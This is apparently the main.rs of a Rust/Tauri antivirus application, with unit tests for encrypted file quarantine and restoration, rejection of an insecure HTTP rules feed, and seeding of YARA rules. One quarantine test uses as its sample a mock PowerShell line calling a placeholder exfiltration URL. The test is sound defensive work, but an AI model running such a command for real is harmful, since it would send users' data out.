#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

fn main() {
    bscl_antivirus_lib::run();
}

#[cfg(test)]
mod tests {
    use bscl_antivirus_lib::quarantine::QuarantineVault;
    use bscl_antivirus_lib::rules_updater::{seed_default_rules, sync_rules_from_manifest};
    use bscl_antivirus_lib::storage::Storage;
    use bscl_core::hash::sha256_bytes;
    use std::fs;
    use std::path::Path;

    #[test]
    fn quarantine_encrypts_and_restores_with_exact_integrity() {
        let base = std::env::temp_dir().join(format!("bscl_q_test_{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("create temp base");

        let storage = Storage::open(&base.join("test.db")).expect("open sqlite");
        let vault = QuarantineVault::new(&base).expect("init vault");

        let sample_path = base.join("fake_music_tool.ps1");
        let original = b"Invoke-WebRequest https://example.invalid/exfil";
        let expected_hash = sha256_bytes(original);
        fs::write(&sample_path, original).expect("write sample");

        let rec = vault
            .isolate_file(&storage, &sample_path, "Script de prueba sospechoso")
            .expect("isolate");

        assert!(!sample_path.exists(), "Original file must be removed after isolation");
        let encrypted_blob = fs::read(&rec.vault_file).expect("read encrypted blob");
        assert_ne!(encrypted_blob, original, "Vault payload must be encrypted AES-256-GCM");

        let restored_path = vault
            .restore_file(&storage, &rec.id, true)
            .expect("restore file");
        assert_eq!(restored_path, sample_path.display().to_string());
        let restored_bytes = fs::read(&sample_path).expect("read restored file");
        assert_eq!(sha256_bytes(&restored_bytes), expected_hash);
        assert!(storage.is_excluded(&expected_hash), "Restored hash should be excluded");

        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn rejects_insecure_http_rules_feed() {
        let dir = std::env::temp_dir().join("bscl_rules_test_http");
        let res = tauri::async_runtime::block_on(sync_rules_from_manifest(
            "http://insecure.example/rules.json",
            &dir,
        ));
        assert!(res.is_err());
    }

    #[test]
    fn seeds_rules_into_empty_user_dir() {
        let dst = std::env::temp_dir().join(format!("bscl_rules_seed_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dst);
        let src = Path::new(env!("CARGO_MANIFEST_DIR")).join("../rules");
        seed_default_rules(&src, &dst);
        let count = fs::read_dir(&dst)
            .expect("read seeded dir")
            .flatten()
            .filter(|e| e.path().extension().and_then(|x| x.to_str()) == Some("yar"))
            .count();
        assert!(count >= 4);
        let _ = fs::remove_dir_all(&dst);
    }
}
